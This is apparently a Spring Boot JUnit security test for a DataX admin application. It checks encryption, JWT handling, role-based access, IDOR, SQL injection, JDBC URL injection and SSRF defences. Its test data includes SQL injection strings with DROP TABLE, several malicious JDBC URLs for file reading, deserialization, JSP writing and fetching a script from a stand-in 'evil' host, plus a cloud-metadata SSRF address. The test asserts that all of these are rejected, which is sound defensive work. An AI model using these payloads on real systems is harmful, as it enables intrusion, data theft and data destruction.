package com.wugui.admin;

import com.wugui.datax.admin.DataXAdminApplication;
import com.wugui.datax.admin.core.util.JacksonUtil;
import com.wugui.datax.admin.entity.JobDatasource;
import com.wugui.datax.admin.entity.JobGroup;
import com.wugui.datax.admin.entity.JobUser;
import com.wugui.datax.admin.mapper.JobUserMapper;
import com.wugui.datax.admin.service.DatasourceQueryService;
import com.wugui.datax.admin.service.JobDatasourceService;
import com.wugui.datax.admin.service.impl.UserDetailsServiceImpl;
import com.wugui.datax.admin.tool.query.DatasourcePoolManager;
import com.wugui.datax.admin.util.AESUtil;
import com.wugui.datax.admin.util.JdbcConstants;
import com.wugui.datax.admin.util.JwtTokenUtils;
import com.wugui.datax.admin.util.SecurityValidator;
import jakarta.servlet.Filter;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Assertions;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.boot.web.servlet.FilterRegistrationBean;
import org.springframework.http.MediaType;
import org.springframework.security.authentication.UsernamePasswordAuthenticationToken;
import org.springframework.security.core.context.SecurityContextHolder;
import org.springframework.security.core.userdetails.UsernameNotFoundException;
import org.springframework.security.crypto.bcrypt.BCryptPasswordEncoder;
import org.springframework.security.test.web.servlet.setup.SecurityMockMvcConfigurers;
import org.springframework.test.context.ActiveProfiles;
import org.springframework.test.util.ReflectionTestUtils;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;
import org.springframework.test.web.servlet.setup.MockMvcBuilders;
import org.springframework.web.context.WebApplicationContext;
import org.springframework.web.filter.UrlHandlerFilter;

import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.Statement;
import java.util.List;
import java.util.Map;

import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

@ActiveProfiles("test")
@SpringBootTest(classes = DataXAdminApplication.class, webEnvironment = SpringBootTest.WebEnvironment.RANDOM_PORT)
public class SecurityHardeningAndOptimizationTest {

    @Autowired
    private WebApplicationContext webApplicationContext;

    @Autowired
    private FilterRegistrationBean<UrlHandlerFilter> trailingSlashUrlHandlerFilter;

    @Autowired
    private JobUserMapper jobUserMapper;

    @Autowired
    private BCryptPasswordEncoder passwordEncoder;

    @Autowired
    private UserDetailsServiceImpl userDetailsService;

    @Autowired
    private JobDatasourceService jobDatasourceService;

    @Autowired
    private DatasourceQueryService datasourceQueryService;

    @Autowired
    private DatasourcePoolManager datasourcePoolManager;

    private MockMvc mockMvc;
    private String adminAuthHeader;
    private String regularUserAuthHeader;
    private Integer regularUserId;
    private Long createdDsId;

    @BeforeEach
    public void setUp() {
        Filter urlFilter = trailingSlashUrlHandlerFilter.getFilter();
        this.mockMvc = MockMvcBuilders.webAppContextSetup(webApplicationContext)
                .addFilters(urlFilter)
                .apply(SecurityMockMvcConfigurers.springSecurity())
                .build();

        this.adminAuthHeader = JwtTokenUtils.TOKEN_PREFIX + JwtTokenUtils.createToken(1, "admin", "ROLE_ADMIN", true);

        JobUser existing = jobUserMapper.loadByUserName("normal_sec_user");
        if (existing == null) {
            JobUser regular = new JobUser();
            regular.setUsername("normal_sec_user");
            regular.setPassword(passwordEncoder.encode("initPass123"));
            regular.setRole("ROLE_USER");
            jobUserMapper.save(regular);
            existing = jobUserMapper.loadByUserName("normal_sec_user");
        }
        this.regularUserId = existing.getId();
        this.regularUserAuthHeader = JwtTokenUtils.TOKEN_PREFIX
                + JwtTokenUtils.createToken(existing.getId(), existing.getUsername(), "ROLE_USER", true);
    }

    @AfterEach
    public void tearDown() {
        if (regularUserId != null) {
            jobUserMapper.delete(regularUserId);
            regularUserId = null;
        }
        if (createdDsId != null) {
            datasourcePoolManager.evictDatasource(createdDsId);
            SecurityContextHolder.getContext().setAuthentication(
                    new UsernamePasswordAuthenticationToken("admin", null, List.of()));
            try {
                jobDatasourceService.removeById(createdDsId);
            } finally {
                SecurityContextHolder.clearContext();
            }
            createdDsId = null;
        }
    }

    @Test
    public void testAes256GcmEncryptionAndLegacyEcbBackwardCompatibility() {
        String plain = "S3cr3t!P@ssw0rd";
        String enc1 = AESUtil.encrypt(plain);
        String enc2 = AESUtil.encrypt(plain);

        Assertions.assertNotNull(enc1);
        Assertions.assertTrue(enc1.startsWith(AESUtil.V2_PREFIX), "New ciphertexts must use v2: AES-GCM format");
        Assertions.assertNotEquals(enc1, enc2, "Random IV must produce distinct ciphertexts for identical plaintexts");
        Assertions.assertEquals(plain, AESUtil.decrypt(enc1));
        Assertions.assertEquals(plain, AESUtil.decrypt(enc2));

        // Legacy AES-ECB ciphertext stored before upgrade must still decrypt cleanly
        String legacyEcbCipher = ReflectionTestUtils.invokeMethod(AESUtil.class, "encryptLegacyEcbForTest", plain);
        Assertions.assertNotNull(legacyEcbCipher);
        Assertions.assertFalse(legacyEcbCipher.startsWith(AESUtil.V2_PREFIX));
        Assertions.assertEquals(plain, AESUtil.decrypt(legacyEcbCipher));
    }

    @Test
    public void testJwtTamperedTokenReturns401AndConfigurableSecretWorks() throws Exception {
        // Tampered/malformed JWT must return 401 JSON, never 500
        mockMvc.perform(get("/api/jobGroup/list")
                        .header(JwtTokenUtils.TOKEN_HEADER, JwtTokenUtils.TOKEN_PREFIX + "not.a.valid.jwt"))
                .andExpect(status().isUnauthorized())
                .andExpect(jsonPath("$.code").value(-1));

        // Missing user throws standard UsernameNotFoundException instead of NPE
        Assertions.assertThrows(UsernameNotFoundException.class,
                () -> userDetailsService.loadUserByUsername("nonexistent_user_xyz"));

        // Custom secret invalidates tokens signed by previous secret
        String oldToken = JwtTokenUtils.createToken(1, "admin", "ROLE_ADMIN", false);
        try {
            JwtTokenUtils.configure("strong_custom_jwt_secret_for_test_only_12345", 3600);
            Assertions.assertFalse(JwtTokenUtils.isUsingDefaultSecret());
            String newToken = JwtTokenUtils.createToken(1, "admin", "ROLE_ADMIN", false);
            Assertions.assertEquals("admin", JwtTokenUtils.getUsername(newToken));
            Assertions.assertThrows(Exception.class, () -> JwtTokenUtils.parseClaims(oldToken));
        } finally {
            JwtTokenUtils.configure(JwtTokenUtils.DEFAULT_SECRET, 86400);
        }
    }

    @Test
    public void testRbacIdorProtectionAndPasswordHashRedaction() throws Exception {
        // Regular user cannot list/add/remove users or create job groups (HTTP 403)
        mockMvc.perform(get("/api/user/pageList")
                        .header(JwtTokenUtils.TOKEN_HEADER, regularUserAuthHeader))
                .andExpect(status().isForbidden());

        JobUser newAdmin = new JobUser();
        newAdmin.setUsername("evil_admin");
        newAdmin.setPassword("evil1234");
        newAdmin.setRole("ROLE_ADMIN");
        mockMvc.perform(post("/api/user/add")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(JacksonUtil.writeValueAsString(newAdmin))
                        .header(JwtTokenUtils.TOKEN_HEADER, regularUserAuthHeader))
                .andExpect(status().isForbidden());

        JobGroup group = new JobGroup();
        group.setAppName("evil-exec");
        group.setTitle("Evil Executor");
        mockMvc.perform(post("/api/jobGroup/save")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(JacksonUtil.writeValueAsString(group))
                        .header(JwtTokenUtils.TOKEN_HEADER, regularUserAuthHeader))
                .andExpect(status().isForbidden());

        // Regular user attempting IDOR password reset on admin -> HTTP 403
        mockMvc.perform(post("/api/user/updatePwd")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"username\":\"admin\",\"password\":\"hacked123\"}")
                        .header(JwtTokenUtils.TOKEN_HEADER, regularUserAuthHeader))
                .andExpect(status().isForbidden());

        // Regular user updating OWN password -> HTTP 200 success
        mockMvc.perform(post("/api/user/updatePwd")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"username\":\"normal_sec_user\",\"password\":\"newOwnPwd123\"}")
                        .header(JwtTokenUtils.TOKEN_HEADER, regularUserAuthHeader))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.code").value(200));

        // Admin user listing must NOT expose BCrypt password hashes
        MvcResult listRes = mockMvc.perform(get("/api/user/pageList")
                        .param("current", "0")
                        .param("size", "999999")
                        .header(JwtTokenUtils.TOKEN_HEADER, adminAuthHeader))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.code").value(200))
                .andReturn();
        String body = listRes.getResponse().getContentAsString();
        Assertions.assertFalse(body.contains("\"password\""), "BCrypt password hash must not be serialized in user list: " + body);
    }

    @Test
    public void testSqlInjectionJdbcUrlInjectionSsrfAndPaginationGuards() throws Exception {
        // 1. BaseForm SQL injection & negative offset / huge page size clamping
        mockMvc.perform(get("/api/jobJdbcDatasource")
                        .param("current", "0")
                        .param("size", "999999")
                        .param("ascs", "id; DROP TABLE job_user--")
                        .param("evilCol) OR 1=1--", "x")
                        .header(JwtTokenUtils.TOKEN_HEADER, adminAuthHeader))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.code").value(0));

        mockMvc.perform(get("/api/job/pageList")
                        .param("current", "0")
                        .param("size", "999999")
                        .param("jobGroup", "0")
                        .param("triggerStatus", "-1")
                        .header(JwtTokenUtils.TOKEN_HEADER, adminAuthHeader))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.code").value(200));

        mockMvc.perform(get("/api/log/pageList")
                        .param("current", "0")
                        .param("size", "999999")
                        .param("jobGroup", "0")
                        .param("jobId", "0")
                        .param("logStatus", "0")
                        .header(JwtTokenUtils.TOKEN_HEADER, adminAuthHeader))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.code").value(200));

        // 2. JDBC URL injection filtering (raw & URL-encoded)
        String[] maliciousUrls = {
                "jdbc:mysql://127.0.0.1:3306/test?allowLoadLocalInfile=true",
                "jdbc:mysql://127.0.0.1:3306/test?%61llowLoadLocalInfile=true",
                "jdbc:mysql://127.0.0.1:3306/test?autoDeserialize=true&queryInterceptors=com.evil.X",
                "jdbc:postgresql://127.0.0.1:5432/test?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext",
                "jdbc:postgresql://127.0.0.1:5432/test?loggerFile=/tmp/pwn.jsp",
                "jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://evil/x.sql'",
                "ldap://127.0.0.1:389/evil"
        };
        for (String badUrl : maliciousUrls) {
            Assertions.assertThrows(IllegalArgumentException.class,
                    () -> SecurityValidator.validateJdbcUrl(badUrl),
                    "Expected malicious JDBC URL to be rejected: " + badUrl);
        }

        // Controller /api/jobJdbcDatasource/test rejects dangerous JDBC URL with HTTP 400
        JobDatasource maliciousDs = new JobDatasource();
        maliciousDs.setDatasource(JdbcConstants.MYSQL);
        maliciousDs.setJdbcUrl("jdbc:mysql://127.0.0.1:3306/test?allowLoadLocalInfile=true");
        mockMvc.perform(post("/api/jobJdbcDatasource/test")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(JacksonUtil.writeValueAsString(maliciousDs))
                        .header(JwtTokenUtils.TOKEN_HEADER, adminAuthHeader))
                .andExpect(status().isBadRequest())
                .andExpect(jsonPath("$.code").value(-1));

        // Safe URLs pass
        SecurityValidator.validateJdbcUrl("jdbc:postgresql://127.0.0.1:5432/dataxweb?currentSchema=public");
        SecurityValidator.validateJdbcUrl("jdbc:mysql://127.0.0.1:3306/app?useSSL=false&serverTimezone=UTC");

        // 3. SSRF protection on /api/log/logDetailCat
        mockMvc.perform(get("/api/log/logDetailCat")
                        .param("executorAddress", "http://169.254.169.254:80")
                        .param("triggerTime", "0")
                        .param("logId", "999999")
                        .param("fromLineNum", "1")
                        .header(JwtTokenUtils.TOKEN_HEADER, adminAuthHeader))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.code").value(500));

        // 4. Read-only SELECT verification & GROUP BY/ORDER BY support on live H2 datasource
        String h2Url = "jdbc:h2:mem:sec_sql_test_" + System.nanoTime() + ";MODE=MySQL;DATABASE_TO_LOWER=TRUE;DB_CLOSE_DELAY=-1";
        try (Connection conn = DriverManager.getConnection(h2Url, "sa", "");
             Statement stmt = conn.createStatement()) {
            stmt.execute("CREATE TABLE sales_sec (dept VARCHAR(32), total_amt INT)");
        }
        JobDatasource ds = new JobDatasource();
        ds.setDatasourceName("sec-h2");
        ds.setDatasource(JdbcConstants.MYSQL);
        ds.setJdbcUrl(h2Url);
        ds.setJdbcUsername("sa");
        ds.setJdbcPassword("");
        ds.setJdbcDriverClass("org.h2.Driver");
        ds.setStatus(1);
        SecurityContextHolder.getContext().setAuthentication(
                new UsernamePasswordAuthenticationToken("admin", null, List.of()));
        try {
            jobDatasourceService.save(ds);
        } finally {
            SecurityContextHolder.clearContext();
        }
        createdDsId = ds.getId();

        // Legitimate SELECT with GROUP BY and ORDER BY succeeds via subquery wrapper
        List<String> cols = datasourceQueryService.getColumnsByQuerySql(
                createdDsId, "SELECT dept, SUM(total_amt) AS sum_amt FROM sales_sec GROUP BY dept ORDER BY dept;");
        Assertions.assertEquals(List.of("dept", "sum_amt"), cols);

        // Non-SELECT or stacked SQL is blocked
        Assertions.assertThrows(IllegalArgumentException.class,
                () -> datasourceQueryService.getColumnsByQuerySql(createdDsId, "DELETE FROM sales_sec"));
        Assertions.assertThrows(IllegalArgumentException.class,
                () -> datasourceQueryService.getColumnsByQuerySql(createdDsId, "SELECT 1; DROP TABLE sales_sec"));
        Assertions.assertThrows(IllegalArgumentException.class,
                () -> datasourceQueryService.getColumns(createdDsId, "sales_sec; DROP TABLE sales_sec--"));
    }
}
